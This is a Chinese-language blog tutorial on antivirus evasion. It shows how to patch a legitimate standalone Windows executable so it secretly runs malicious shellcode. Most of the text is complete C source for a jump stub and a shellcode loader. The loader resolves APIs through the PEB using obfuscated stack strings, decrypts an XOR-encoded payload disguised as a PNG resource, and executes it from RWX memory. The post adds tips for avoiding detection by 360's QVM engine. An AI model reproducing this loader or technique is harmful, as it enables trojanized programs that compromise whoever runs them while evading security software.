---
title: "Patch"
date: 2026-12-09 23:20:00 +08:00
tags:
 - 免杀
 - PE
 - Patch
categories:
 - 免杀
---

# Patch

通过对二进制层面的代码进行替换，将恶意的shellcode插入到正常的程序中。

## 0x01 选择合适的exe

exe运行必须独立，不需要动态加载任何DLL，如：将EXE从安装目录拖到桌面后，双击运行不影响程序运行。

![image](/img/patch/image-20261209-2320-001.png)

![image](/img/patch/image-20261209-2320-002.png)

## 0x02 选择合适的代码段

用IDA pro打开要patch的exe程序

![image](/img/patch/image-20261209-2320-003.png)

在main函数中寻找合适的函数进行替换，主要替换sub类函数并且尽量避免使用条件、循环里的sub类函数

![image](/img/patch/image-20261209-2320-004.png)

因为要进行二进制层面的替换，因此长度必须选择一个合适的，可以考虑对两个函数段进行替换。

第一段：程序可运行到此处，大小偏小，仅仅实现跳转功能

第二段：无论程序是否运行到此处，这里实现加载bin的功能（加载器，如果函数体够大也可以直接放无阶段的shellcode，11M左右可过360检测）。

寻找第一段时先查看函数大小是否合适（一个跳转shellcode大约为0x70）

![image](/img/patch/image-20261209-2320-005.png)

然后通过断点形式，查看主程序是否会执行到断点处。

![image](/img/patch/image-20261209-2320-006.png)

如果大小合适且主程序能执行到断点处，那么该函数可用作第一段跳转函数。

接下来可根据加载器大小选择另一个函数进行替换，该函数无需考虑是否会被执行

按照长度排序寻找一个合适的函数进行替换，这里选择sub_7FF622216BB0

![image](/img/patch/image-20261209-2320-007.png)

至此选择出两个合适的函数，接下来需要计算出函数的RVA，然后进一步计算出FOA，实现二进制层面代码替换。

RVA计算可通过如下方式

首先获得函数起始地址：00007FF6221D0620

![image](/img/patch/image-20261209-2320-008.png)

接着计算程序在内存中的基地址

![image](/img/patch/image-20261209-2320-009.png)

用函数地址-基址就是RVA了

![image](/img/patch/image-20261209-2320-010.png)

RVA = 0x7FF6221D0620 - 0x7FF622190000 = 40620

![image](/img/patch/image-20261209-2320-011.png)

| 函数名 | RVA | FOA | 大小 |
| --- | --- | --- | --- |
| sub_7FF6221D0620 | 40620 | 3FA20 | 15F |
| sub_7FF622216BB0 | 46590 | 45990 | 13F3 |

根据此表进行替换

## 0x03 VS配置

因为shellcode要独立运行，使用VS编译时候需要做特定配置

关闭SDL检查

![image](/img/patch/image-20261209-2320-012.png)

关闭优化

![image](/img/patch/image-20261209-2320-013.png)

禁用安全检查

![image](/img/patch/image-20261209-2320-014.png)

不输出清单文件

![image](/img/patch/image-20261209-2320-015.png)

不生成调试信息

![image](/img/patch/image-20261209-2320-016.png)

自定义函数入口点

![image](/img/patch/image-20261209-2320-017.png)

## 0x04 jump函数编写

该函数用作替换patch的函数一，跳转动作只需要获得程序基址+跳转函数的RVA然后通过函数指针形式执行及可。

程序基地址可以通过PEB或得

```
PPEB peb = GetPEB(); // 直接通过gs寄存器拿到PEB地址
 PPEB_LDR_DATA ldr = peb->Ldr;

 // InMemoryOrderModuleList 双向链表，第一个节点是exe本身
 PLIST_ENTRY head = &ldr->InMemoryOrderModuleList;
 PLIST_ENTRY current = head->Flink;

 PLDR_DATA_TABLE_ENTRY entry = CONTAINING_RECORD(current, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
 DWORD64 baseAddress = (DWORD64)entry->DllBase;
```

使用函数指针执行强制跳转

```
DWORD jumpTo = 0x00086BB0;
 ((void(*)())(baseAddress + jumpTo))();
```

完整代码如下

```
#include <windows.h>
//结构体定义
typedef struct _UNICODE_STRING {
 USHORT Length;
 USHORT MaximumLength;
 PWSTR Buffer;
} UNICODE_STRING, * PUNICODE_STRING;

typedef struct _LDR_DATA_TABLE_ENTRY {
 LIST_ENTRY InLoadOrderLinks;
 LIST_ENTRY InMemoryOrderLinks;
 LIST_ENTRY InInitializationOrderLinks;
 PVOID DllBase;
 PVOID EntryPoint;
 ULONG SizeOfImage;
 UNICODE_STRING FullDllName;
 UNICODE_STRING BaseDllName;
 ULONG Flags;
 SHORT LoadCount;
 SHORT TlsIndex;
 LIST_ENTRY HashLinks;
 PVOID SectionPointer;
 ULONG CheckSum;
 ULONG TimeDateStamp;
 PVOID LoadedImports;
 PVOID EntryPointActivationContext;
 PVOID PatchInformation;
} LDR_DATA_TABLE_ENTRY, * PLDR_DATA_TABLE_ENTRY;

typedef struct _PEB_LDR_DATA {
 ULONG Length;
 BOOLEAN Initialized;
 PVOID SsHandle;
 LIST_ENTRY InLoadOrderModuleList;
 LIST_ENTRY InMemoryOrderModuleList;
 LIST_ENTRY InInitializationOrderModuleList;
} PEB_LDR_DATA, * PPEB_LDR_DATA;

typedef struct _PEB {
 BOOLEAN InheritedAddressSpace;
 BOOLEAN ReadImageFileExecOptions;
 BOOLEAN BeingDebugged;
 BOOLEAN Spare;
 HANDLE Mutant;
 PVOID ImageBaseAddress;
 PPEB_LDR_DATA Ldr;
 // 省略其他字段
} PEB, * PPEB;

#define GetPEB() ((PPEB)__readgsqword(0x60))

VOID Mymain() {
 PPEB peb = GetPEB(); // 直接通过gs寄存器拿到PEB地址
 PPEB_LDR_DATA ldr = peb->Ldr;

 // InMemoryOrderModuleList 双向链表，第一个节点是exe本身
 PLIST_ENTRY head = &ldr->InMemoryOrderModuleList;
 PLIST_ENTRY current = head->Flink;

 PLDR_DATA_TABLE_ENTRY entry = CONTAINING_RECORD(current, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
 DWORD64 baseAddress = (DWORD64)entry->DllBase;
 DWORD jumpTo = 0x00086BB0;
 ((void(*)())(baseAddress + jumpTo))();
}
```

将exe编译好后提取text段，复制到patch的函数地址1

![image](/img/patch/image-20261209-2320-018.png)

替换

![image](/img/patch/image-20261209-2320-019.png)

接着使用同样方法编写加载器，同样通过PEB动态获取Kernel32的地址，然后遍历其导出表获得

GetProcAddress的地址，然后再加载获得loadlibrary的地址，这样就可以调用任意dll与任意dll的函数。

然后就可以编写加载器了，这里使用最简单的virtualalloc分配空间，然后通过读取资源节的1.png获得恶意程序内容。主函数如下所示：

```
VOID Mymain() {
 HMODULE hKernel32 = GetKernel32BaseAddress();
 char loadlibrary_a[] = {
 'L', 'o', 'a', 'd', 'L', 'i', 'b', 'r', 'a', 'r', 'y', 'A', '\0'
 };
 My_LoadLibraryA myLoadlibrary = (My_LoadLibraryA)MyGetProcAddress(hKernel32, loadlibrary_a);

 //目标DLL名称
 char user32_a[] = {
 'u', 's', 'e', 'r', '3', '2', '.', 'd', 'l', 'l', '\0'
 };

 char kernelbase_a[] = { 'k','e','r','n','e','l','b','a','s','e','.','d','l','l','\0' };
 HMODULE hKernelBase = myLoadlibrary(kernelbase_a);

 //目标函数名称
 char findresource_w[] = {
 'F','i','n','d','R','e','s','o','u','r','c','e','W','\0'
 };

 char sizeofresource[] = {
 'S','i','z','e','o','f','R','e','s','o','u','r','c','e','\0'
 };
 char loadresource[] = {
 'L','o','a','d','R','e','s','o','u','r','c','e','\0'
 };
 char lockresource[] = {
 'L','o','c','k','R','e','s','o','u','r','c','e','\0'
 };

 char messagebox_a[] = {
 'M','e','s','s','a','g','e','B','o','x','A','\0'
 };

 char VirtualAlloc_a[] = {
 'V','i','r','t','u','a','l','A','l','l','o','c','\0'
 };

 //函数实例化

 My_VirtualAlloc myvirtualalloc = (My_VirtualAlloc)MyGetProcAddress(hKernel32, VirtualAlloc_a);

 My_FindResourceW pFindResourceW = (My_FindResourceW)MyGetProcAddress(hKernelBase, findresource_w);
 My_SizeofResource pSizeofResource = (My_SizeofResource)MyGetProcAddress(hKernelBase, sizeofresource);
 My_LoadResource pLoadResource = (My_LoadResource)MyGetProcAddress(hKernelBase, loadresource);
 My_LockResource pLockResource = (My_LockResource)MyGetProcAddress(hKernelBase, lockresource);

 PPEB peb = GetPEB(); // 直接通过gs寄存器拿到PEB地址
 PPEB_LDR_DATA ldr = peb->Ldr;

 // InMemoryOrderModuleList 双向链表，第一个节点是exe本身
 PLIST_ENTRY head = &ldr->InMemoryOrderModuleList;
 PLIST_ENTRY current = head->Flink;

 PLDR_DATA_TABLE_ENTRY entry = CONTAINING_RECORD(current, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
 HMODULE hMod = (HMODULE)entry->DllBase;

 //// 查找资源
 wchar_t png_w[] = { L'P', L'N', L'G', L'\0' };
 WORD resourceId = 1;
 HRSRC hRes = pFindResourceW(hMod, MAKEINTRESOURCEW(resourceId), png_w);

 DWORD resSize = pSizeofResource(hMod, hRes);

 HGLOBAL hLoaded = pLoadResource(hMod, hRes);

 BYTE* pData = (BYTE*)pLockResource(hLoaded);

 LPVOID lp = myvirtualalloc(NULL, resSize, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
 mymemcpy(lp, pData, resSize);
 BYTE* buf = (BYTE*)lp;

 DWORD key = 0x20255202;
 xor_decrypt(buf, resSize, key);
 // 执行shellcode
 ((void(*)())lp)();

}
```

实现效果

![image](/img/patch/image-20261209-2320-020.png)

完整代码如下

```
#include <windows.h>
#include "myHeader.h"

void xor_decrypt(BYTE* data, SIZE_T size, DWORD key);
BYTE* FindResourceRaw(HMODULE hModule, LPCWSTR typeName, WORD resourceId, DWORD* pSize);
static int my_wstrcmp(const WCHAR* a, const WCHAR* b);
HMODULE GetKernel32BaseAddress();
FARPROC MyGetProcAddress(HMODULE hModule, LPCSTR lpProcName);
PVOID GetBaseFromPEB();
void* mymemcpy(void* dest, const void* src, size_t n);
void xor_decrypt_second_layer(BYTE* data, SIZE_T size, const char* key_arr, SIZE_T key_len);

#pragma pack(push, 1)
#define GetPEB() ((PPEB)__readgsqword(0x60))
// 资源目录结构定义
typedef struct _MY_IMAGE_RESOURCE_DIRECTORY_ENTRY {
 union {
 struct {
 DWORD NameOffset : 31;
 DWORD NameIsString : 1;
 };
 DWORD Name;
 WORD Id;
 };
 union {
 DWORD OffsetToData;
 struct {
 DWORD OffsetToDirectory : 31;
 DWORD DataIsDirectory : 1;
 };
 };
} MY_IMAGE_RESOURCE_DIRECTORY_ENTRY;

#pragma pack(pop)
//后续使用
//
//
// 1. 在头文件中定义好函数指针类型
// 2. Mymain中定义好函数字符数组
// 3. 调用myLoadlibrary和MyGetProcAddress获取函数地址实例化并使用
//
//
//

VOID Mymain() {
 HMODULE hKernel32 = GetKernel32BaseAddress();
 char loadlibrary_a[] = {
 'L', 'o', 'a', 'd', 'L', 'i', 'b', 'r', 'a', 'r', 'y', 'A', '\0'
 };
 My_LoadLibraryA myLoadlibrary = (My_LoadLibraryA)MyGetProcAddress(hKernel32, loadlibrary_a);

 //目标DLL名称
 char user32_a[] = {
 'u', 's', 'e', 'r', '3', '2', '.', 'd', 'l', 'l', '\0'
 };

 char kernelbase_a[] = { 'k','e','r','n','e','l','b','a','s','e','.','d','l','l','\0' };
 HMODULE hKernelBase = myLoadlibrary(kernelbase_a);

 //目标函数名称
 char findresource_w[] = {
 'F','i','n','d','R','e','s','o','u','r','c','e','W','\0'
 };

 char sizeofresource[] = {
 'S','i','z','e','o','f','R','e','s','o','u','r','c','e','\0'
 };
 char loadresource[] = {
 'L','o','a','d','R','e','s','o','u','r','c','e','\0'
 };
 char lockresource[] = {
 'L','o','c','k','R','e','s','o','u','r','c','e','\0'
 };

 char messagebox_a[] = {
 'M','e','s','s','a','g','e','B','o','x','A','\0'
 };

 char VirtualAlloc_a[] = {
 'V','i','r','t','u','a','l','A','l','l','o','c','\0'
 };

 //函数实例化

 My_VirtualAlloc myvirtualalloc = (My_VirtualAlloc)MyGetProcAddress(hKernel32, VirtualAlloc_a);

 My_FindResourceW pFindResourceW = (My_FindResourceW)MyGetProcAddress(hKernelBase, findresource_w);
 My_SizeofResource pSizeofResource = (My_SizeofResource)MyGetProcAddress(hKernelBase, sizeofresource);
 My_LoadResource pLoadResource = (My_LoadResource)MyGetProcAddress(hKernelBase, loadresource);
 My_LockResource pLockResource = (My_LockResource)MyGetProcAddress(hKernelBase, lockresource);

 PPEB peb = GetPEB(); // 直接通过gs寄存器拿到PEB地址
 PPEB_LDR_DATA ldr = peb->Ldr;

 // InMemoryOrderModuleList 双向链表，第一个节点是exe本身
 PLIST_ENTRY head = &ldr->InMemoryOrderModuleList;
 PLIST_ENTRY current = head->Flink;

 PLDR_DATA_TABLE_ENTRY entry = CONTAINING_RECORD(current, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
 HMODULE hMod = (HMODULE)entry->DllBase;

 //// 查找资源
 wchar_t png_w[] = { L'P', L'N', L'G', L'\0' };
 WORD resourceId = 1;
 HRSRC hRes = pFindResourceW(hMod, MAKEINTRESOURCEW(resourceId), png_w);

 DWORD resSize = pSizeofResource(hMod, hRes);

 HGLOBAL hLoaded = pLoadResource(hMod, hRes);

 BYTE* pData = (BYTE*)pLockResource(hLoaded);

 LPVOID lp = myvirtualalloc(NULL, resSize, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
 mymemcpy(lp, pData, resSize);
 BYTE* buf = (BYTE*)lp;

 DWORD key = 0x20255202;
 xor_decrypt(buf, resSize, key);
 // 执行shellcode
 ((void(*)())lp)();

}

//第一层解密
void xor_decrypt(BYTE* data, SIZE_T size, DWORD key)
{
 for (SIZE_T i = 0; i < size; i++) {
 unsigned char key_val = key % (i + 1);
 data[i] ^= key_val & 0xFF;
 }
}

void* mymemcpy(void* dest, const void* src, size_t n)
{
 if (dest == NULL || src == NULL)
 return NULL;
 char* pDest = static_cast <char*>(dest);
 const char* pSrc = static_cast <const char*>(src);
 if (pDest > pSrc && pDest < pSrc + n)
 {
 for (size_t i = n - 1; i != -1; --i)
 {
 pDest[i] = pSrc[i];
 }
 }
 else
 {
 for (size_t i = 0; i < n; i++)
 {
 pDest[i] = pSrc[i];
 }
 }

 return dest;
}

//函数自实现

wint_t my_towlower(wint_t wc)
{
 // 只转换英文字母 A-Z，其余字符原样返回
 if (wc >= L'A' && wc <= L'Z')
 return wc + (L'a' - L'A');
 return wc;
}

int my_wcsicmp(const wchar_t* s1, const wchar_t* s2)
{
 if (s1 == s2) return 0; // same pointer (or both NULL)
 if (!s1) return -1;
 if (!s2) return 1;

 while (*s1 && *s2) {
 wint_t c1 = my_towlower((wint_t)*s1);
 wint_t c2 = my_towlower((wint_t)*s2);
 if (c1 != c2)
 return (c1 < c2) ? -1 : 1;
 ++s1; ++s2;
 }

 if (*s1 == *s2) return 0;
 return (*s1 == 0) ? -1 : 1;
}

int my_strcmp(const char* s1, const char* s2)
{
 // 循环比较每个字符
 while (*s1 && (*s1 == *s2)) {
 s1++;
 s2++;
 }

 // 当遇到不同字符或字符串结束时
 return (unsigned char)*s1 - (unsigned char)*s2;
}

//获取kernel32.dll基址和函数地址
HMODULE GetKernel32BaseAddress() {
 // 获取 PEB 地址
 PPEB pPeb = (PPEB)__readgsqword(0x60);

 // 获取模块加载列表头
 PLIST_ENTRY pListHead = &pPeb->Ldr->InLoadOrderModuleList;
 PLIST_ENTRY pListEntry = pListHead->Flink;
 // 遍历模块列表
 while (pListEntry != pListHead) {
 PLDR_DATA_TABLE_ENTRY pEntry = CONTAINING_RECORD(pListEntry, LDR_DATA_TABLE_ENTRY, InLoadOrderLinks);
 // 比较模块名称，查找 kernel32.dll
 wchar_t ker_w[] = { L'k', L'e', L'r', L'n', L'e', L'l', L'3', L'2', L'.', L'd', L'l', L'l', L'\0' };

 if (my_wcsicmp(pEntry->BaseDllName.Buffer, ker_w) == 0) {
 return (HMODULE)pEntry->DllBase;
 }

 pListEntry = pListEntry->Flink;
 }

 return NULL;
}

FARPROC MyGetProcAddress(HMODULE hModule, LPCSTR lpProcName) {
 if (!hModule || !lpProcName) return NULL;

 // 获取 DOS 头
 PIMAGE_DOS_HEADER pDosHeader = (PIMAGE_DOS_HEADER)hModule;
 if (pDosHeader->e_magic != IMAGE_DOS_SIGNATURE) return NULL;

 // 获取 NT 头
 PIMAGE_NT_HEADERS pNtHeaders = (PIMAGE_NT_HEADERS)((BYTE*)hModule + pDosHeader->e_lfanew);
 if (pNtHeaders->Signature != IMAGE_NT_SIGNATURE) return NULL;

 // 获取导出表
 DWORD exportDirRVA = pNtHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
 if (exportDirRVA == 0) return NULL;

 PIMAGE_EXPORT_DIRECTORY pExportDir = (PIMAGE_EXPORT_DIRECTORY)((BYTE*)hModule + exportDirRVA);

 // 获取导出函数、名称和序号表
 PDWORD pFunctions = (PDWORD)((BYTE*)hModule + pExportDir->AddressOfFunctions);
 PDWORD pNames = (PDWORD)((BYTE*)hModule + pExportDir->AddressOfNames);
 PWORD pNameOrdinals = (PWORD)((BYTE*)hModule + pExportDir->AddressOfNameOrdinals);

 // 遍历名称表，查找函数名
 for (DWORD i = 0; i < pExportDir->NumberOfNames; i++) {
 LPCSTR pFuncName = (LPCSTR)((BYTE*)hModule + pNames[i]);
 if (my_strcmp(pFuncName, lpProcName) == 0) {
 // 获取函数地址
 WORD ordinal = pNameOrdinals[i];
 DWORD funcRVA = pFunctions[ordinal];
 return (FARPROC)((BYTE*)hModule + funcRVA);
 }
 }
 return NULL;
}
```

## 0x05 其他

在选择patch的exe时也要注意尽可能避免热门程序，如qq，wechat这些。

另外对抗360的qvm时，尽可能采用一些非常规加密，如滚动异或进行。
